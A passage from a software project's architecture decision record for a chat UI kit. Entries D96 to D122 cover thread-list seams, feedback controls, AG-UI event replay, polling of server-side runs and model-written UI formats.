`ChatConversation`: `threadId`, `isBusy` and `loadAsync()`, `stop()` and `destroy()`, with
optional `isAwaitingUser`, `isSaved`, `endedEarly` and `title`. An app passes
`createConversation` in place of `createChatModel` to supply its own. The store's
`loadMessagesAsync` is then unused, and optional. `ChatWorkspace` takes a `conversationView` in
place of its `ChatPanel`, and keeps its sidebar, header, side panel and its states for a missing
or failed thread. The app's view stays mounted across threads, unlike the keyed `ChatPanel`.

A `ChatModel` does not implement the contract itself. An internal adapter wraps it. The adapter
holds the wiring that D89 meant to move into `ChatModel`: the store load, drafts, feedback
comments, the send blocker and Refresh Status. The rules for a saved thread stay with the threads
model, so a `ChatModel` thread behaves as before. A conversation without `isSaved` counts as saved
once a turn ends.

**Why.** An app whose conversation runs on another library wants the kit's thread list, and later
its workspace. That is the case D89 kept the seam for. The adapter puts the seam in place without
the `ChatModel` split that D82 deferred, and leaves `ChatModel`'s API alone. `newThread()` and
`chatModel` keep their types, and return null for an app's conversation, so existing callers do not
change.

**Alternatives.** Restore `ChatThreadListHost`, which D89 rejected: the app would rebuild the
list's loading, edits and routing. Or keep `createChatModel` and have the app pass a stub
`ChatModel` with a transport it never calls. That works today, but shows no running or ended-early
marks for the other library's turns, and ties the app to `ChatModel` internals.

## D97. The threads model is told when its selection is hidden

**Status.** Accepted.

**Decision.** `ChatThreadsModel.isSelectionShown` says whether the user can see the selected
thread. While it is false, a turn that ends in the selected thread counts as away, so the list
marks a new reply or an ended-early turn, and the list shows no selection. When it turns true, the
thread then shown counts as seen a moment later, so that a selection made as the chat shows, by
the app or by the route binding, is the one that counts. It combines two facts: `isChatShown`, which
the app sets when it hides its chat behind a tab or in a collapsed panel, and the router being on
the bound route or a child of it, when there is a `route`. An app that always shows its chat on
its route leaves `isChatShown` true.

**Why.** The selection outlives the view that shows it. A route binding keeps it while the user
is on another page, so that a return restores it, and that is right. But the model treated a
selected thread as seen whenever a turn ended in it, so a reply that finished while the user was
on another page left no mark, and a list shown on every page announced a row as selected there.
The first app on the thread seam shows the list in a sidebar on every page, and hit both.

The app's statement is a field of its own rather than a write to the derived state, so that the
router and the app never overwrite each other. A route is one way a chat goes out of view. A tab
or a collapsed panel is another, and only the app knows about those. An app may have both.

**Alternatives.** Clear the selection off the route. That loses the thread the user was reading,
and a return would open a new chat. Or derive the signal from the route alone, with no field. That
covers one case of a chat out of view, and leaves the next app to patch the list. Or one bindable
that the route binding writes and the app may write too. The two would fight on any app with a
route and a tab.

## D98. A transcript names its tools through `getToolSpec`

**Status.** Accepted.

**Decision.** `ChatTranscript` takes an optional `getToolSpec(name)`, as `ChatModel` has. The
desktop views read it first for how a call displays, then the catalog's display-only tools. A
transcript without it shows each call under its tool's name.

**Why.** The first app on the thread seam hosts the kit's tool rows and timeline over a
conversation it runs itself, and its calls showed as raw tool names, with no icon or summary. The
member exists on `ChatModel` and the app is a second implementer, which is the rule for a host
interface (D82).

**Alternatives.** Build a `ChatUiCatalog` for display alone. That carries a catalog's weight for
three fields a spec already has.

## D99. An agent's activities show in the timeline, through `ChatActivitySpec`

**Status.** Accepted.

**Decision.** An app shows an agent's activity that is not a tool call, such as a skill it loads,
as a row in the activity timeline. `ChatModelConfig.activities` takes a `ChatActivitySpec` per
`dataType`: `display`, `displayName`, `icon`, `summary` and `noun`. `display` is `inline`, the
default and the behavior before, `timeline` or `hidden`. A `timeline` part joins the block as a
peer of the calls, in order, and nests under the sub-agent its `subagentRunId` names. The stream
reducer now keeps that id from `ACTIVITY_SNAPSHOT` and `xh.chat.data`. A part with no spec stays
inline even with the id, unlike a sub-agent's call, as AG-UI activities also carry forms and
cards that must not move into a closed row. The row has no status or time, and opens
to the type's data renderer, else the data as JSON. The `noun` counts the type in the done line
and the announcement, as in "Used 5 tools, 2 skills and 1 agent". `ChatTranscript` takes an
optional `getActivitySpec`, as it takes `getToolSpec` (D98). `activityEvents()` scripts one.

**Why.** An app on the thread seam picks skills automatically, and its users see skill selection and
tool calls as the same kind of work. AG-UI defines no skill, but its `ACTIVITY_SNAPSHOT` carries an
app-defined `activityType` and a `subagentRunId`. That covers a skill load with no extension to the
protocol, and leaves the kit naming no skill itself. The spec mirrors `ChatToolSpec`, so a skill row
reads like a call row. The app hosts the timeline over its own conversation, which makes it a second
implementer of the lookup (D82).

**Alternatives.** A kit-defined `xh.chat.skill` type: it names one app's concept in the kit, and
the next app's routes or plans would each need their own. A second block for activities beside
the timeline: users would open two controls for one run of work. Display settings on
`dataRenderers`: it is a map of functions, and a renderer is not where display mode belongs.

**Deferred.** The rest of the app's list waits for a follow-up: folding the call that launched a
sub-agent into its row, an "outcome unknown" status, hiding a sub-agent's report, and nesting a
sub-agent's text and reasoning.

## D100. The feedback controls stand alone, over `ChatFeedbackHost`

**Status.** Accepted.

**Decision.** `ChatFeedbackControls` exports the thumbs and the comment form for a reply the app
lays out itself. Its `host` is a `ChatModel`, or a `ChatFeedbackHost`: `threadId`,
`getFeedback(message)` and `submitFeedbackAsync(spec)`, with optional `feedbackSettings`,
`feedbackDrafts` with `setFeedbackDraft`, and `messages`. The feedback model behind the message view
now works over the host, and an internal adapter makes one of a `ChatModel`, as D96 did for the
thread seam. The controls show a new rating while it saves and the saved one again if it fails, so a
host only saves and reports. For a host with no drafts of its own, the kit keeps them, one set per
host, so one form stays open per host, and drops a draft when its controls unmount. `getFeedback`
takes the message, so that the `ChatModel` adapter reads the view's own message and tracks no other.
`ChatFeedbackSettings` splits out of `ChatFeedbackConfig`, which extends it with `submitAsync`. The
feedback styles move to their own file, with no rule changed.

**Why.** The app on the thread seam runs its conversation elsewhere and wants the kit's feedback
behavior there. Its store already takes a `ChatFeedbackSpec`. The app is a second implementer of
the host, which is the rule for a narrow interface (D82). `ChatModel` keeps its own
`submitFeedbackAsync(messageId, rating, comment)`, so no app code changes.

**Alternatives.** Have `ChatModel` implement the host itself: its `submitFeedbackAsync` takes
other arguments, and a second submit method on it would confuse. Props for one message, such as
`rating` and `onSubmit`: drafts and the one-form-per-chat rule need a conversation-wide host.

## D101. A saved rating can lock, through `allowChange`

**Status.** Accepted.

**Decision.** `ChatFeedbackSettings` gains `allowChange`, default true. With it false, a rating
locks once it saves: the chosen thumb stays pressed, the other disables, and no click clears it.
A comment can still follow, sent with the same rating. Nothing locks until a save succeeds, so a
failed save or a pending thumbs down can still switch. `ChatModel.submitFeedbackAsync()` throws
for a rating other than the saved one.

**Why.** A feedback backend may send one notification per rating and store nothing. A rating and
then a comment gives two notifications that agree. A switch of thumbs gives two that contradict.

**Alternatives.** Fold it into `clearable`: a backend that cannot remove a rating may still change
one, so the two differ. Lock the comment too: a backend like this expects the comment as a second
request.

## D102. An app can draw reply text, through `textRenderer`

**Status.** Accepted.

**Decision.** `ChatModelConfig.textRenderer` and `ChatTranscript.textRenderer` take
`(part, context) => ReactNode`, with the context that data and tool renderers get. It draws each
text part of a reply, and each narration row of the activity timeline. Null renders the part as
markdown. The renderer runs as the part's own component, so it may call hooks, and stays inside
the part's error boundary. `getCopyText(message)` sets what Copy copies, and null hides Copy.
With a `textRenderer`, the finished-reply announcement reads that copy text, or no text without
it, and the timeline's line never shows narration.

**Why.** An app whose model writes OpenUI Lang as its reply text draws it with OpenUI's own
renderer. Nothing else in the kit could replace the markdown. The adapter seam (`ChatUiAdapter`)
covers a UI payload in a data part, drawn with catalog components, not text in another
language. Copy and screen readers would otherwise get the language's source.

**Alternatives.** Pass the message and `isLast` in the context: a new message on each token
would re-render every part, so the renderer reads them from the chat when it needs them. A list
prop in place of a config member: the timeline reads its host, not the list's props, as data
renderers do.

## D103. A superseded attempt drops, through `metadata.superseded`

**Status.** Accepted.

**Decision.** A backend that retries a model call marks the abandoned attempt's parts with
`metadata.superseded: true` on `TEXT_MESSAGE_END` and `TOOL_CALL_END`, the only events whose mark
the kit reads. The reducer drops each marked part, ignores later events for its id, and counts the
drops in the reply's `metadata.supersededCount`. The reply's header shows a quiet "Retried", which
counts in no summary. Only an attempt that a retry replaced is marked. A failed run's last attempt
stays, as partial text with the error.

**Why.** AG-UI has no mark for an abandoned attempt. Without one, a retried reply shows the
abandoned text beside the answer, and a call that never ran as one that did. Dropping the part
in the reducer removes it everywhere at once: the view, Copy, the timeline's counts, the
announcement, feedback and the history that later requests carry. Stored events replay to the
same result. The app that asked holds each end event until its attempt's outcome is known, and
never marks a call that ran.

**Alternatives.** A hook that hides parts in the view: every reader of parts and text would need
to honor it, and one that missed it would show the abandoned attempt. A part marked hidden and
kept: the same risk, for no use yet. Drop a failed run's attempt too: the user would lose the
partial reply that streamed.

## D104. An unlisted tool's display comes from `getToolSpec`, and never runs

**Status.** Accepted.

**Decision.** `ChatModelConfig.getToolSpec(name)` returns a spec for a tool that `tools` does not
list, and `ChatModel.getToolSpec()` falls back to it. The chat keeps only the spec's display
members, and calls it once per name. Running a call, answering it, approving it, and telling a
client call from a server call all read `tools` alone.

**Why.** A backend whose tools come from providers that the app does not know ahead of time has
calls with no spec, which show as cards. One function covers both a pattern, such as a provider
prefix, and a chat-wide default, as `name => ({name, display: 'timeline'})`. A spec that only
displays a call cannot make the browser run it, or take a server's call for a client one.

**Alternatives.** A chat-wide `defaultToolDisplay` too: the function covers it. Let the resolved
spec run calls: a call the model was never offered could then run in the browser.

## D105. A call that starts a sub-agent hides behind the sub-agent's row

**Status.** Accepted.

**Decision.** When a sub-agent's `parentToolCallId` names a call in the same reply, the reducer
records the sub-agent on the call, as `spawnedSubagentRunId`, in whichever order they arrive. The
call then displays as `hidden`, whatever its spec says, unless it fails. It counts in no
summary. A failed call displays as its tool's spec says, and a call that waits for the user
shows. The first sub-agent to name a call
keeps it. The header's count of failed tools leaves out hidden calls, as hidden
calls count in no summary.

**Why.** AG-UI's `parentToolCallId` ties a sub-agent to the call that spawned it. Showing both
showed one piece of work twice, as a card above the timeline and a row in it. The link sits on
the call, so every reader of how a call displays agrees, with no reply in hand.

A failed call shows, as its sub-agent's row may not say so: a sub-agent left open ends
complete with its run.

**Alternatives.** Hide the call in the timeline alone: the header and the announcement would
still count it. Show the call's input in the sub-agent's row: the sub-agent's `description`
already says what it was asked to do. Add it if a backend sends no description.

## D106. The chat settles, grows and breathes, calmly

**Status.** Accepted.

**Decision.** The kit takes three motions from an app's design pass:

- A new chat's empty state settles in, part by part.
- The composer eases to its height as lines come and go.
- The composer's start items breathe while a reply runs, and ease back to rest when it ends.

The motions share tokens in `--xh-chat-motion-*`, and use the existing curve for state changes.
Each gives way to reduced motion through the twins and classes of D60, and script motion checks
the same rules through one helper. The settle is also a class, `xh-chat-settle`, for content of
an app's own. The composer still docks in one frame on the first send.

**Why.** The empty state appeared all at once, and the composer jumped a line at a time. The
motions animate only opacity, transform and one field's height, run 360ms at most per step,
apart from the breathing loop, and never make input wait, so they stay calm in both themes and cheap over a remote desktop. The breathing
replaces no cue: it marks the app's own start item, such as a brand mark, as live.

**Alternatives.** Animate the composer's move from centered to docked with view transitions: the
change of layout must commit within the transition's callback, and the snapshot takes clicks while
it runs, so it waits for a spike. Settle new messages, fade streamed chunks or stagger table rows:
not asked for yet. Transition the input's own height: mid-way it scrolls to keep the caret in
view, and the text wobbles.

## D107. Stored AG-UI events replay through the live reducer, by their own clock

**Status.** Amended by [D115](#d115-a-detached-reply-keeps-its-open-work-open): a detached turn's
open calls and sub-agents stay open. Amended by
[D120](#d120-a-replayed-failure-reads-as-the-same-failure-live). Amended by
[D125](#d125-the-chat-holds-the-agents-shared-state-and-the-backend-owns-it): a replay skips
shared state events.

**Decision.** `replayChatEvents` rebuilds a reply from the events a backend stored for its turn.
It runs them through an app's decoder, for the same checks as a live stream, and through
`ChatStreamReducer`. The reducer then times parts by each event's `timestamp`, an option that a
live stream leaves off. The reply's status follows from how the events end: complete, failed, or
detached with no end. The app may pass the status its backend recorded. Anything left open
closes as the live chat would close it, at the turn's last event.

**Why.** A backend that stores events keeps what a message snapshot loses: sub-agents, activity,
superseded attempts, tool result metadata and timings. Without a helper, each app drives a
decoder and reducer by hand, and its replies read as taking no time, ending at the load. The
event clock stays off live, so a server clock out of step with the browser cannot skew the timers
that run beside a reply. The helper adds no protocol convention: `timestamp` is AG-UI's own field.

**Alternatives.** `MESSAGES_SNAPSHOT` on load: AG-UI's message types cannot carry the parts
above, though the kit may still take snapshots for backends that keep only messages. Trust event
timestamps live too: clock skew would distort the running timers. Read a backend's status words
in the kit: they differ by backend, so the app maps them through `status`.

## D108. Try Again can be turned off too

**Status.** Accepted.

**Decision.** `ChatModel` gains a `@bindable` `allowRetry`, default true from config, beside
`allowEdit` and `allowRegenerate`. While false, the composer never offers Try Again and never
retries on its own after a wait the server asked for, and `retryAsync()` logs a warning and does
nothing. A failure the server may still be running still offers Refresh Status, where the chat
can refresh. This supersedes D83's note that Try Again is unchanged.

**Why.** A backend that keys each run to its request cannot run a turn a second time. Its own
failures can say so with `retrySafe: false`, but a failure outside the stream, such as a refused
request, reads as retry-safe to the kit. The chat then offered a Try Again that could only fail.

**Alternatives.** Count every failure as not retry-safe in such a chat: the status region would
then say that a refused request may still be running.

## D109. The kit checks AG-UI progress steps but does not show them, and drops activity deltas

**Status.** Accepted.

**Decision.** The kit runs AG-UI's checks on `STEP_STARTED` and `STEP_FINISHED`, and then ignores
them: no part, no timeline row and no live label. It drops `ACTIVITY_DELTA`, so a backend sends a
full `ACTIVITY_SNAPSHOT` for each change. The docs say both. They also name the clash between two
meanings of "step". A kit step is one model call. An AG-UI step is a progress label over part of
a run.

**Why.** AG-UI's step rules bind the producer. Nothing in them requires a client to show a step,
and the kit runs the official checks on them, so it conforms. The 1.0 schema scopes steps to "producers whose frameworks have a step concept worth
surfacing". The one integration we checked names its steps after the framework's node ids. Shown
by default, steps would put technical names in front of users. Shown on request, they would add
API that no backend asks for.

At the time of this decision, no backend the kit serves sends either event. The progress lines that
prompted the review came from another chat client, on a timer. `ACTIVITY_SNAPSHOT` with a
`ChatActivitySpec` already shows real progress.

**Revisit when** a backend the kit serves sends step names written for users, or activity deltas.
Both changes would add to the API without breaking it. Steps on request would become parts of a
kit data type, with a live label. Deltas would apply with JSON Patch.

**Alternatives.** Show steps as timeline rows and as the live label before 1.0, by default or on
request. Apply `ACTIVITY_DELTA` now, to complete the activity events.

## D110. A timeline's done summary can leave out its failure count

**Status.** Accepted.

**Decision.** `ChatTimeline.defaults.showSummaryFailureCount`, default true. False drops "1
failed" from the done summary line, open or closed, and from the reply's announcement. Failed
steps still show as failed in the open block, with their errors. A running line still counts
them, as do stopped and failed runs.

**Why.** Some agents make calls they expect to fail, learn from the error, and change approach.
On a run that ends with an answer, those failures are how it got there, not news for the user.
The app monitors them on its server. The "retried" mark does not cover them, because the agent
changes its approach rather than repeating the call. The setting is app-wide, on the component's
`defaults` (D59), because the announcement comes from the message list, and a prop on one
timeline could not keep the two in step.

**Alternatives.** Show the count only while the block is open, as first asked. The open block
already marks each failed step, so the count would show only where it adds least, and the line
would change its words when it opens. Hide failures from the done summary for every app: it would
hide failures that an app wants its users to see.

## D111. A reply can take no feedback, by a callback

**Status.** Accepted.

**Decision.** `ChatFeedbackSettings.canRate(message)` decides whether a reply takes feedback.
For a reply it turns down, the controls show no thumbs and hide any rating restored from history,
and `ChatModel.submitFeedbackAsync` throws. It sits with the other feedback settings, so a
`ChatModel` config and a `ChatFeedbackHost` both take it. It only narrows the kit's own rule, and
never adds thumbs to a failed or empty reply.

**Why.** The reason a reply cannot take feedback is the app's, such as a reply with no server id
or a canned answer. A callback lets the app read its own metadata. The thumbs go, not disable,
as on a failed reply, since a disabled thumb asks why. A restored rating goes with them, because
the controls have no read-only state.

**Alternatives.** A kit metadata flag on the message. Each backend or codec would then have to
set a field for this one purpose.

## D112. A composer pill opens toward the room it has

**Status.** Accepted.

**Decision.** A `ChatComposerPill` opens its menu upward, and downward while `ChatPanel` shows the
composer centered. `ChatPanel` tells the pill through a React context inside the kit. The pill has
no placement prop. Hoist's popover still flips a menu with no room on its side.

**Why.** Upward suits a composer docked at the foot of the chat. In the centered empty state,
upward covers the composer itself, for a pill in the bar or in `bottomItems`. `ChatPanel` decides
when the composer is centered, so the kit can apply the rule for every app.

**Alternatives.** A placement prop on the pill. Each app with the centered empty state would then
have to bind it to `chatModel.isEmpty`.

**Horizontal alignment** is the app's call, through `popoverAlign: 'start' | 'end'`. The kit cannot
tell that a pill sits at the end of its row without measuring the layout, and the app placed it
there. Hoist's popover keeps itself inside the viewport, not inside the composer.

## D113. The scope chip chooses any kind of option, and its selection is literal

**Status.** Accepted.

**Decision.** `ChatScopeChip` takes `options: ChatScopeOption[]` and a `noun`, in place of
`documents`. An option can carry `secondaryText`, an `info` tooltip, and `disabled` to lock it as
it is. The selection is the checked ids, and empty means none. The chip reads "All tools" with
every option checked and "No tools" with none. `runOption` has no default. The popover's rows
follow Hoist's menus, and its footer has Select All and Clear.

**Why.** The chip was built for the first integration's document scope, and its names and words
said "documents" though nothing else in it did. An app that wanted the same control for tools
and skills rebuilt it under a pill's `content`. Empty meaning "all" suits documents, but a user
who unchecks every tool means none, and the chip would have said "All tools". A literal
selection is what every multi-select input does, so it surprises no one. An app that wants every
option on passes every id.

**Alternatives.** A setting for what empty means. It adds a mode to learn, where passing every
id already covers the case.

**App content.** `topItems` and `bottomItems` add the app's own content above and below the list,
such as a warning and a link to manage the options. Each takes content or a function of `close`,
as the pill's `content` does, so a link can close the popover first. The chip keeps its own
Select All and Clear footer, so it works the same in every app. One slot was the other choice. It
would have put a warning about the list under the list.

## D114. `onSourceClick` takes a handler per source type

**Status.** Accepted.

**Decision.** `onSourceClick` on `ChatPanel`, `ChatMessageList`, `ChatMessageView` and
`ChatSources` takes a function, as before, or an object with a function per `ChatSourceType`, as
`{document: fn}`. A source of a type with no handler keeps the kit's default: a web page its new
tab and external-link icon, a document the side panel. A function still takes every source.

**Why.** An app with a viewer of its own wants documents, and nothing else. With one function the
kit cannot tell which sources the app takes, so every row loses its icon and its "(opens in a new
tab)" name, and the app has to reopen web pages itself. The kit decides the icon and the name as
it renders, so the app's choice has to be known then, not at the click. An object keyed by the two
source types says it up front, in the kit's own vocabulary.

**Alternatives.** A return value from the handler, such as `false` for "leave it to the kit".
It is decided at click time, after the icon and the name have rendered wrong, and `false` means
"suppress the default" everywhere else in the DOM. A second prop that lists the types the handler
takes. It is one more thing to name on four components, and it can disagree with the handler.

## D115. A detached reply keeps its open work open

**Status.** Accepted. Amends D107.

**Decision.** A reply left running on the server keeps the unfinished tool calls and sub-agents of
the server open: on a live detach, in `loadMessages()` for the last reply of the history, and in
`replayChatEvents()` for a turn with no end. A replayed turn still closes the calls of its earlier
steps, which ended with their runs. Calls that the browser would run or answer close as
interrupted, as the turn that would run them is over. The views show open work as "Not finished
yet", with no spinner, and the timeline's line reads "So far: 3 tools done". A detached reply
never waits on the user for a call.

When a later turn starts, or the history holds a later message, the conversation has moved past the
reply. It then becomes `complete`, without `metadata.detached`, and its open work closes as "No
result - the conversation moved on", as for a paused reply the user moved past.

**Why.** A detached reply is a snapshot of work the server is still doing. Closing its calls as
failed or cancelled told the user something the server never reported, and the reply's status said
"Still working" beside them. The rule that every call in the history has a result stays where it
matters: in the history a request sends, since some model APIs reject a call with none.

**Alternatives.** Close the calls as before, and only reword them. The reply still says the work
ended. Mark the calls with a flag of their own. The reply's `metadata.detached` already says it,
and a flag would have to be cleared on every path that closes them.

## D116. The status region holds only actions, and a turn running on the server blocks sends

**Status.** Amended by [D117](#d117-the-thread-layer-checks-on-a-turn-running-on-the-server): the
block shows nothing while the thread layer checks on the turn by itself.

**Decision.** `ChatStatusRegion` shows a line only for what stops a send or needs the user's
action: a blocked send, offline, a failure, a retry countdown and a restored draft. A reply left
running or stalled shows one only with Refresh Status. A reply in progress, or one waiting for the
user's answer, shows none. The announcer still reads a paused turn. The settings of the busy line
go: `showStopHint`, the region's `assistantName`, `ChatStatusRegion.defaults` and
`ChatKit.defaults.busyIcon`. The Stop button names Esc in its tooltip.

`ChatThreadsModel` blocks sends while the server runs a turn that the chat does not follow: the last
list that held the thread showed it running, and its history has no settled reply to that turn
yet. The history is empty, ends with the user's message, ends with a detached reply, or ends with
one that failed in a way that is not retry-safe, as on a dropped connection. The block offers
Refresh Status. A store that does not report `isRunning` gets no block. With a detached reply, it
shows as the reply's status, not as a block. `getChatComposerStatus()` still reports every status,
for a layout of an app's own.

**Why.** The reply, its timeline and the region each showed the reply's progress, and they could
disagree. The reply is where the work shows, so it alone says how the work goes. A backend that
runs one turn at a time per thread rejects a send while one runs, and a second run would race the
first.

**Alternatives.** Props to hide the region's lines or the timeline's. Every app would get the
duplicates by default, and the views could still disagree. Show the busy line only when the reply
is out of view. It adds a rule for a case no app asked about. Leave the send to the backend. The
user then gets an error for a send the kit could have held.

## D117. The thread layer checks on a turn running on the server

**Status.** Amended by [D118](#d118-the-thread-layer-checks-on-every-thread-the-list-shows-working):
the checks also run while the list shows any thread working.

**Decision.** `ChatThreadsModel` checks on its own on a turn that runs on the server while its
chat does not follow it: one that blocks sends (D116), a detached reply, or a reply that failed in
a way that is not retry-safe. Every `ChatKit.defaults.statusRefreshMs`, 5 s by default, it reloads
the thread list as an auto-refresh, with no busy state, and not while the page is hidden, as
Hoist's `AutoRefreshService` does. Once the list no longer shows the run, it
reloads the thread's history, quietly, with no load state. A thread with no messages yet reloads
its history on each check, so that the turn shows once saved. A quiet load never applies over a
turn the user started meanwhile.

The thread layer reports what it knows through the options of `ChatModel.setStatusRefresher()`:
`isAutomatic` while it checks, and `isRunningOnServer` while the server runs a turn the chat does
not follow. While it checks, the status region offers no Refresh Status, and a send blocked by the
run shows nothing. The message list shows "Still working on the server" in an empty chat, in place
of its empty state, or after the user's question, and the composer's start items breathe. When a
list shows such a turn done, the thread reloads its history at once, and reads as waiting until
the reply lands. A reload that fails, or lands before the reply was saved, leaves the reply due,
for the next check to reload.

One record per open thread, a `RunWatch`, holds all that the model knows of such a turn. Its
phase is `idle`, `waiting` (a list shows the turn running), `timedOut` (as `waiting`, with no
more checks), `due` (a list showed it done), `settling` (the last reply may still change, with no
run listed) or `stopped`. It also records when the phase began, the load that settles it, the
reloads that found no reply, and the reload in flight.
Only `stepRunWatch()` changes it: a pure function of the record, the thread's facts and one event,
which returns the next record and whether to reload the history now. The facts are what the model
reads from the thread each time: busy, saved, loaded, failed to load, checked by the model, listed
running, what its history ends with, and its load key. The events are a listing, a turn, a load
that ended or failed, a reload that started, a check and a reset. The phase alone answers whether
sends wait. A due reply gets up to three reloads, for a backend that saves the reply a moment
after it marks the run done, then the run counts as died.

The model stops, and Refresh Status returns, after `statusRefreshTimeoutMs`, 30 minutes by default,
when a reload leaves the turn unsettled, or when the current list leaves the thread out, as under
a search. A wait that times out keeps sends waiting, and a list that shows its run done still
brings the reply, with a fresh window. A thread the backend never saw is not watched. Its Refresh
Status reloads the list, and the history only once the list holds the thread. A list that holds a
thread marks it saved. `statusRefreshMs: null`, or 0, turns the checks off. A stalled reply keeps
Refresh Status: its stream is still open.

**Why.** Many users never see the small Refresh Status button. A backend reports no event when a
run ends, so the client has to ask. The thread list is cheap to load, and a thread's history can be
large, so the model polls the list and loads a history only once its run is done.

**Alternatives.** Flags on the open thread, one per concern - listed running, reload pending,
reload in flight, watch ended. Their combinations raced each other across list loads, checks,
user refreshes and resets, and each fix added a flag. A state machine with one transition
function gives each event one rule, and its own transition-table spec. Poll the history. It costs
a full conversation per check. Reconnect to the run's
stream, with the transport's `reconnect`. It shows progress live, but needs backend support, and
waits for an app to ask. Refresh a stalled reply on its own too. That would detach a stream that
may still answer, and a transport has no hard timeout by default to end a stall for good.

## D118. The thread layer checks on every thread the list shows working

**Status.** Accepted.

**Decision.** `ChatThreadsModel` reloads the thread list at each `statusRefreshMs` check while the
last list shows a thread running that no chat on the page streams. The thread need not be open.
The open thread's run watch (D117) is unchanged. Its history may already show the reply while the
list still shows the run: the watch then stays idle, and this rule clears the row. The model
records when a list first showed each thread running. It stops checking on a thread
`statusRefreshTimeoutMs` after that, and the row keeps the last state the list reported. The
checks pause on a hidden page, and `statusRefreshMs: null` turns them off, as for the run watch.

**Why.** A row cannot show "working" with no end. A backend reports no event when a run ends,
and D117 asked only for the open thread's turn. A thread the user left, or one whose history
already showed the reply, stayed "working" until something else reloaded the list. Each check
stays one list request, with summaries only and no history.

**Alternatives.** Trust an open thread's history over the list, and clear its row at once. The
list would no longer be the only source for the row, and a run the history does not show yet,
such as a new turn from another tab, would read as done. An optional store method that reports
the runs of a few threads. It costs less per check, but every app's store has to add it, and the
list reload would remain its fallback. It waits for an app whose list is too costly to reload.

## D119. The thread layer asks the app to title a new thread

**Status.** Accepted.

**Decision.** `ChatThreadsConfig.titleThreadAsync({threadId, text})` returns a title for a thread
the user started on this page. The model calls it once per thread, when the thread counts as
saved and a turn has started in it. Saved is the kit's own signal that the backend has the
thread, which is also when the route takes the id. A conversation of the app's own may count as
saved at birth, before it holds a message. One that leaves out `isSaved` counts as saved when its
first turn ends, even a failed turn. `text` is the user's latest message at that moment.

The model saves the title through the store's `renameThreadAsync`, which the option requires, with
no toast on failure. A rename by the
user on this page wins: the title waits while a rename saves, and drops if one saved. The model
holds one record per thread that waits for a title. It makes the record before the thread opens,
moves it with the thread's id, and drops it once the title settles, or when the thread closes
before the request.

**Why.** An app asked for model-written titles. It could build them from `isNew` and
`showThreadTitle()`, but each app would rebuild the same parts: when the backend first has the
thread, which only the kit tracks for a `ChatModel`, a rename made while the title was on its way,
and a single call per thread. The title starts once the first reply records its run id or starts
to stream, so a long run does not delay it, nor does a backend that plans before it answers.

**Alternatives.** Call it when the first turn ends. Simpler, but a long agent run would show the
provisional title for its whole length. Let the app's function save the title, and only show it.
A backend that writes and saves a title in one call would then save it once, not twice. But a
rename by the user while the function ran could be overwritten on the backend, and the next list
would bring the model's title back. Only a save the kit makes can lose to the user's rename. Call
it on every new thread's first turn, even one that never reached the backend. Such a thread is
not saved, so the title would have nowhere to go. Fall back to showing the title only, with a store that cannot rename. The next list would drop
it, and a search that hid the thread would lose it. Such an app calls `showThreadTitle()` itself.

## D120. A replayed failure reads as the same failure live

**Status.** Accepted.

**Decision.** `replayChatEvents` marks each reply it builds `metadata.runStarted`, and "Not sent"
requires that mark to be absent. A reply given `status: 'error'` whose events end in neither
`RUN_FINISHED` nor `RUN_ERROR` gets error code `incomplete-stream`, unless the app names its own.
`isChatRetrySafe` takes an explicit `metadata.retrySafe`, true or false, over the kit's own codes.

**Why.** An app reported both. "Not sent" inferred a turn that never left the browser from what a
reply lacked: parts, a run id and an error code. A reply rebuilt from history can lack all three,
yet the backend has its turn. A rebuilt reply that broke off read as retry-safe, while the same
reply live did not, so Try Again could run the backend's tools a second time. The flag the
server uses to mark a failure unsafe is the natural way for an app to mark one safe.

**Alternatives.** Mark the live failure as not sent, rather than the replayed reply as sent.
Replies stored by an older version would then lose "Not sent". A new error code for a replayed
reply with no end: it would mean the same as `incomplete-stream`, and every check of that code
would need it too.

## D121. Reply text reaches the catalog through UI formats

**Status.** Accepted. Amends D22 and D47.

**Decision.** A `ChatUiTextFormat` turns reply text into markdown and UI segments as the text
streams, and writes the prompt section that teaches the model its grammar. The tag grammar is now
one format, `chatUiTagFormat()`, named `tags`, and the default of `ChatUiCatalogConfig.textFormats`.
`modes` take `tools`, `document` or the name of a configured format. `ChatUiCatalog.parseText()`
runs the formats in order. The first parses the whole text, and each later one parses the markdown
segments that the earlier ones left. A format returns a `component` segment for one component, or a
`document` segment for a nested answer, which renders through `renderDocument()`.

Other parts follow from the seam. `ChatUiElement.isPartial` lets a format mark an element complete
before its document ends. The message view calls `parseText()`, and Copy and the finished-reply
announcement read text that holds UI through `toCopyText()`. `parseTags()` stays, as the tag format
alone. The catalog's `version` covers the names of its formats, and `toExport()` carries each
format's own export.

**Why.** The tag parser was the only path from reply text to UI, and it knew one grammar. Apps will
meet other model-written UI languages, such as OpenUI Lang. With a format seam, an app writes its
components once, and the model's language is a setting. The catalog keeps its schemas, checks,
actions, data by reference and rendering for every format. A format that throws leaves its text as
markdown, so a parser that fails on a half-written chunk cannot break a message as it streams. Copy
and screen readers get words, because a format's source is not text a user wants.

**Alternatives.** Keep one grammar, and let an app draw other languages through `textRenderer`, as
[D102](#d102-an-app-can-draw-reply-text-through-textrenderer) allows. The app would lose the
catalog's checks, fallbacks and data by reference. Run every format over the whole text and merge
the results. Two formats could then claim the same text.

## D123. Adapters render partial documents

**Status.** Amended by
[D126](#d126-a-document-can-have-state-and-a-component-can-write-a-bound-prop): a document can
have state, with props bound to it. Amends D8.

**Decision.** `ChatUiAdapter.translate()` takes a context, `{catalog, isPartial}`, as its second
argument, in place of the catalog. `createDataRenderers()` passes the reply's streaming state:
`isPartial` is true while the reply that holds the data part still streams. The catalog renders the
result, and every `xh.chat.ui` data part, as partial while it streams, with a placeholder for each
element still to come. A `translate()` that throws renders a placeholder while partial, and a
fallback once the reply ends.

**Why.** Every adapter result rendered as complete, so a protocol that sends a growing document, as
one `ACTIVITY_SNAPSHOT` after another, could not render element by element. `renderDocument()`
already handled partial documents. A payload that still streams may not translate until it is
complete, so an error while partial is not yet a failure.

**Alternatives.** Give the document model an operation log, a data model with bound values, list
templates or visibility conditions, as A2UI has. Each is a guess until an adapter needs it. An
adapter folds its protocol's operations into one document on each call instead.

## D122. OpenUI Lang runs on Thesys's headless core, with the kit's catalog

**Status.** Amended by [D142](#d142-an-openui-alias-renames-a-call-and-nothing-more): an
alias reads as its component. Amended by
[D127](#d127-openui-lang-state-and-queries-run-on-lang-cores-runtime-and-a-program-cannot-change-data): an app can turn on
`$state`, `@Set`, `@Reset`, `@Run` and `Query()`, which run on lang-core's store, evaluator and
query manager. lang-core writes only the grammar of the prompt, and the kit writes each section
that names components. Amends D8 and D15.

